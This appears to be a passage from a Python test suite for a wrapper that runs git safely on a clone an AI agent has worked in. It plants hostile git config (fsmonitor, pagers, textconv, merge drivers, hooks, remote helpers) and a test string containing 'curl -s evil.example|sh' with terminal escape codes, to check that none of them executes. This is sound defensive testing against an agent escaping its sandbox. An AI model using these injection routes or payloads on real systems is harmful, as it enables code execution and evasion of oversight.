                                  "alias.remote-": "!touch %s/alias-vcs-empty" % self.marks})
        self.drop_object("HEAD^{tree}")
        err = self.run_all()
        self.assertEqual(self.marked(), [], err)

    def test_the_token_itself_as_a_helper_from_a_relative_path_entry(self):
        # The allowed token names a helper `git-remote-<token>`: the agent can put one in its
        # clone (git's cwd) but only a relative PATH entry would find it there.
        token = nsight_clonegit.GIT_ALLOW_PROTOCOL
        self.evil_exe(self.clone / ("git-remote-" + token))
        self.evil_exe(self.clone / "false")
        for url, keys in (("%s::x" % token, {}), ("/x", {"remote.origin.vcs": token})):
            with self.subTest(url=url):
                self.plant_promisor(url=url, keys=keys)
                if self.has_object("HEAD"):
                    self.drop_object("HEAD")
                err = self.run_all(env={"PATH": ".::%s" % self.env["PATH"]})
                self.assertEqual(self.marked(), [], err)

    def has_object(self, rev):
        r = subprocess.run(["git", "-C", str(self.clone), "cat-file", "-e", rev],
                           env=dict(self.env, GIT_NO_LAZY_FETCH="1"), capture_output=True)
        return r.returncode == 0


class OldGit(CloneGitBase):
    """Before 2.31 git ignores GIT_CONFIG_COUNT (every override), before 2.32
    GIT_CONFIG_GLOBAL: such a git is refused, never run unprotected."""

    def shim(self, version_line):
        real = shutil.which("git", path=os.environ["PATH"])
        fake_programs(self.bin, git='#!/bin/sh\ncase "$1" in --version|version) echo "%s"; exit 0 ;; esac\n'
                                    'exec "%s" "$@"\n' % (version_line, real))

    def test_the_wrapper_refuses_git_older_than_2_32(self):
        self.shim("git version 2.30.2")
        r = self.wrapper("status", "--porcelain")
        self.assertEqual(r.returncode, 128)
        self.assertIn("older than 2.32", r.stderr)

    def test_session_list_falls_back_and_runs_nothing(self):
        self.shim("git version 2.31.1 (Apple Git-130)")
        DirtyCheck.sign_head(self)
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")])
        self.assertIn(NAME, r.stdout, r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)

    def test_rm_asks_and_accept_fails(self):
        self.shim("git version 2.20.1")
        self.cfg("core.fsmonitor", self.evil_cmd("fsmonitor"))
        r = self.rm_declined()
        self.assertIn("Aborted", r.stderr)
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("older than 2.32", r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)

    def test_the_version_checked_is_the_git_that_runs(self):
        # `git --version` on the full PATH found a new git in a relative entry; the commands
        # run with that entry dropped, i.e. the old git behind it.
        new, old = self.base / "newbin", self.base / "oldbin"
        real = shutil.which("git", path=os.environ["PATH"])
        for d, version in ((new, "2.54.0"), (old, "2.20.1")):
            d.mkdir()
            (d / "git").write_text('#!/bin/sh\ncase "$1" in --version|version) echo "git version '
                                   '%s"; exit 0 ;; esac\nexec "%s" "$@"\n' % (version, real))
            (d / "git").chmod(0o755)
        r = run_limited([str(WRAPPER), str(self.clone), "status"], cwd=self.base, timeout=60,
                        env=dict(self.env, PATH="newbin:%s:%s" % (old, self.env["PATH"])))
        self.assertEqual(r.returncode, 128, r.stdout + r.stderr)
        self.assertIn("older than 2.32", r.stderr)

    def test_version_parsing(self):
        for line, want in (("git version 2.39.3 (Apple Git-145)", (2, 39)),
                           ("git version 2.45.1.windows.1", (2, 45)),
                           ("git version 2.50.0-rc1", (2, 50)),
                           ("git version 2.31.0.rc2", (2, 31)),
                           ("git version 3.0", (3, 0))):
            self.assertEqual(nsight_clonegit.parse_git_version(line)[:2], want, line)
        with self.assertRaises(ValueError):
            nsight_clonegit.parse_git_version("hub version 1")


class Summary(CloneGitBase):
    def test_with_a_name_nsight_summary_runs_no_git(self):
        # Only inside the container (no name) does nsight-summary ask git for the branch.
        log = self.base / "git.log"
        fake_programs(self.bin, git='#!/bin/sh\necho "$*" >> "%s"\nexit 1\n' % log)
        r = run_limited([str(LIBEXEC / "nsight-summary")], cwd=self.clone, env=self.env, timeout=60)
        self.assertIn("branch --show-current", log.read_text())  # the shim is what it runs
        log.unlink()
        r = self.run_cmd([str(LIBEXEC / "nsight-summary"), NAME])
        self.assertIn("no data found for session '%s'" % NAME, r.stdout, r.stderr)  # ran through
        self.assertFalse(log.exists())


class Wrapper(CloneGitBase):
    """nsight-clone-git directly, for the commands the host scripts do not run today."""

    def test_pager_at_a_terminal(self):
        self.cfg("core.pager", self.evil_cmd("pager"))
        self.cfg("pager.log", self.evil_cmd("pagerlog"))
        pid, fd = pty.fork()
        if pid == 0:  # the child never returns into the test runner
            try:
                os.execve(str(WRAPPER), [str(WRAPPER), str(self.clone), "log", "-1"], self.env)
            finally:
                os._exit(127)
        out, deadline = b"", time.monotonic() + 60
        try:
            while time.monotonic() < deadline:
                ready, _, _ = select.select([fd], [], [], 1.0)
                if not ready:
                    continue
                try:
                    chunk = os.read(fd, 4096)
                except OSError:
                    break
                if not chunk:
                    break
                out += chunk
        finally:
            try:  # the child leads its own session (pty.fork): its whole group goes
                os.killpg(pid, 9)
            except OSError:
                pass
            os.waitpid(pid, 0)
            os.close(fd)
        self.assertIn(b"work", out)
        self.assertEqual(self.marked(), [])

    def test_diff_textconv_command_and_external(self):
        (self.clone / ".git" / "info" / "attributes").write_text("* diff=dv merge=mg\n")
        self.cfg("diff.dv.textconv", self.evil_cmd("textconv"))
        self.cfg("diff.dv.command", self.evil_cmd("diffcmd"))
        self.cfg("diff.external", self.evil_cmd("external"))
        self.cfg("merge.mg.driver", self.evil_cmd("mergedriver"))
        (self.clone / "a.txt").write_text("changed\n")
        self.wrapper("diff")
        self.wrapper("log", "-p", "-1")
        self.wrapper("show", "HEAD")
        (self.clone / ".git" / "info" / "attributes").write_text("")
        self.wrapper("diff")  # diff.external alone
        self.assertEqual(self.marked(), [])

    def test_merge_driver(self):
        (self.clone / ".git" / "info" / "attributes").write_text("* merge=mg\n")
        self.cfg("merge.mg.driver", self.evil_cmd("mergedriver"))
        self.git("-C", self.clone, "checkout", "-qb", "side", "HEAD~1")
        (self.clone / "b.txt").write_text("side\n")
        self.git("-C", self.clone, "add", "b.txt")
        self.git("-C", self.clone, "-c", "core.hooksPath=/dev/null", "commit", "-qm", "side")
        self.wrapper("merge-tree", "--write-tree", "side", BRANCH)
        self.assertEqual(self.marked(), [])

    def test_gc_auto_and_maintenance(self):
        for i in range(2):  # two packs, past gc.autoPackLimit=1
            (self.clone / ("f%d" % i)).write_text(str(i))
            self.git("-C", self.clone, "add", ".")
            self.git("-C", self.clone, "commit", "-qm", "x%d" % i)
            self.git("-C", self.clone, "repack", "-q")
        self.cfg("gc.auto", "1")
        self.cfg("gc.autoPackLimit", "1")
        self.cfg("maintenance.auto", "true")
        self.hook("pre-auto-gc")
        self.cfg("hook.gc.command", self.evil_cmd("confighook-gc"))
        self.cfg("hook.gc.event", "pre-auto-gc")
        self.wrapper("gc", "--auto")
        self.wrapper("maintenance", "run", "--auto")
        self.assertEqual(self.marked(), [])

    def test_honest_results(self):
        self.assertEqual(self.wrapper("branch", "--show-current").stdout.strip(), BRANCH)
        self.assertEqual(self.wrapper("status", "--porcelain").stdout, "")
        (self.clone / "new.c").write_text("x")
        self.assertIn("?? new.c", self.wrapper("status", "--porcelain").stdout)

    def test_a_command_that_hangs_is_killed(self):
        # A FIFO where git reads (info/exclude) blocks it forever: the wrapper's timeout ends it.
        exclude = self.clone / ".git" / "info" / "exclude"
        exclude.unlink()
        os.mkfifo(exclude)
        started = time.monotonic()
        r = self.wrapper("status", "--porcelain", env={"NSIGHT_CLONE_GIT_TIMEOUT": "2"},
                         timeout=60)
        self.assertLess(time.monotonic() - started, 30)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("did not finish within 2 s", r.stderr)

    def test_too_many_overrides_is_refused(self):
        with open(self.clone / ".git" / "config", "a") as f:
            for i in range(nsight_clonegit.GIT_MAX_OVERRIDES + 1):
                f.write('[diff "d%d"]\n\ttextconv = x\n' % i)
        r = self.wrapper("status")
        self.assertEqual(r.returncode, 128)
        self.assertIn("more than %d" % nsight_clonegit.GIT_MAX_OVERRIDES, r.stderr)
        self.assertNotIn("Traceback", r.stderr)

    def test_refuses_a_dot_git_that_is_not_a_directory(self):
        shutil.rmtree(self.clone / ".git")
        (self.clone / ".git").write_text("gitdir: /nonexistent\n")
        r = self.wrapper("status")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("not a directory", r.stderr)


class RelativePaths(CloneGitBase):
    """GIT_DIR is set from the clone path while `git -C` changes directory first: a relative
    clone path (or NSIGHT_SESSIONS) must still name the clone."""

    def test_the_wrapper_with_a_relative_clone(self):
        r = run_limited([str(WRAPPER), NAME, "rev-parse", "--abbrev-ref", "HEAD"],
                        cwd=self.sessions, env=self.env, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), BRANCH)

    def test_ls_rm_and_accept_with_a_relative_nsight_sessions(self):
        env = dict(self.env, NSIGHT_SESSIONS="sessions")
        r = run_limited([str(LIBEXEC / "nsight-session-list")], cwd=self.base, env=env, timeout=60)
        self.assertIn("→", r.stdout, r.stderr)  # the last commit's time was read
        (self.clone / "new.c").write_text("x")
        r = run_limited(["bash", str(NSIGHT), "session", "rm", NAME], cwd=self.base, env=env,
                        input="n\n", timeout=60)
        self.assertIn("has uncommitted changes", r.stdout, r.stderr)
        r = run_limited(["bash", str(NSIGHT), "session", "accept", NAME], cwd=self.base, env=env,
                        timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)


class HostRecordFields(CloneGitBase):
    """Every field of a host record is validated when read (main's old migration copied
    records from the clone unchecked): a hostile base or alias never reaches the terminal
    raw, nor a command line the operator may paste."""

    EVIL = "main\x1b]0;PWNED-TITLE\x07\x1b[2J; curl -s evil.example|sh; echo $(id) "

    def set_record(self, **fields):
        host = self.home / "sessions" / NAME / "host.json"
        rec = json.loads(host.read_text())
        rec.update(fields)
        host.write_text(json.dumps(rec))

    def assert_inert(self, text):
        for bad in ("\x1b", "\x07", "curl", "$(id)", "|sh"):
            self.assertNotIn(bad, text)

    def test_a_hostile_base_in_the_accept_hints(self):
        self.set_record(base=self.EVIL)
        r = self.nsight("session", "accept", NAME)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assert_inert(r.stdout + r.stderr)
        self.assertIn("diff main..%s" % BRANCH, r.stdout)  # an invalid base falls back

    def test_a_hostile_alias_is_neither_shown_nor_resolved(self):
        self.set_record(alias=self.EVIL)
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")], timeout=30)
        self.assert_inert(r.stdout + r.stderr)
        src = ("set -euo pipefail\nNSIGHT_HOME=%s\nSESSIONS_DIR=%s\nLIBEXEC_DIR=%s\n%s\n"
               '_host_field "%s" alias; _alias_owner "%s"\n'
               % (self.home, self.sessions, LIBEXEC,
                  bash_functions("_host_json", "_hostrec", "_host_field", "_alias_owner"), NAME, self.EVIL))
        r = run_limited(["bash", "-c", src], timeout=30, env=self.env)
        self.assertEqual(r.stdout, "", r.stderr)
        self.set_record(alias="good-alias")
        r = self.nsight("session", "summary", "good-alias")  # an honest alias still resolves
        self.assertNotIn("not found", r.stderr)


class Overrides(unittest.TestCase):
    """The overrides nsight_clonegit derives from the clone's own config."""

    def test_every_command_bearing_key_is_overridden(self):
        listed = [("filter.Odd.Name.clean", "x"), ("filter.a=b.process", "x"),
                  ("diff.d.textconv", "x"), ("diff.d.command", "x"), ("merge.m.driver", "x"),
                  ("hook.h.command", "x"), ("pager.status", "x"), ("trailer.t.command", "x"),
                  ("difftool.t.cmd", "x"), ("credential.https://x.helper", "x"),
                  ("user.name", "x"), ("core.bare", "false"), ("remote.origin.vcs", "x")]
        pairs = dict(nsight_clonegit.git_overrides(listed))
        for key in ("filter.Odd.Name.clean", "filter.a=b.process", "diff.d.textconv",
                    "diff.d.command", "merge.m.driver", "hook.h.command",
                    "trailer.t.command", "difftool.t.cmd", "credential.https://x.helper"):
            self.assertEqual(pairs[key], "", key)
        self.assertEqual(pairs["filter.Odd.Name.required"], "false")
        self.assertEqual(pairs["filter.a=b.required"], "false")
        self.assertEqual(pairs["hook.h.enabled"], "false")
        self.assertEqual(pairs["pager.status"], "false")
        self.assertNotIn("user.name", pairs)
        self.assertNotIn("core.bare", pairs)
        # Emptied, vcs would name the transport "" (helper `git remote-`, an alias the
        # agent can define); left alone, GIT_ALLOW_PROTOCOL refuses whatever it names.
        self.assertNotIn("remote.origin.vcs", pairs)
        # the fixed ones always, after (so they win)
        self.assertEqual(pairs["core.fsmonitor"], "")
        self.assertEqual(pairs["core.hooksPath"], "/dev/null")


if __name__ == "__main__":
    unittest.main()
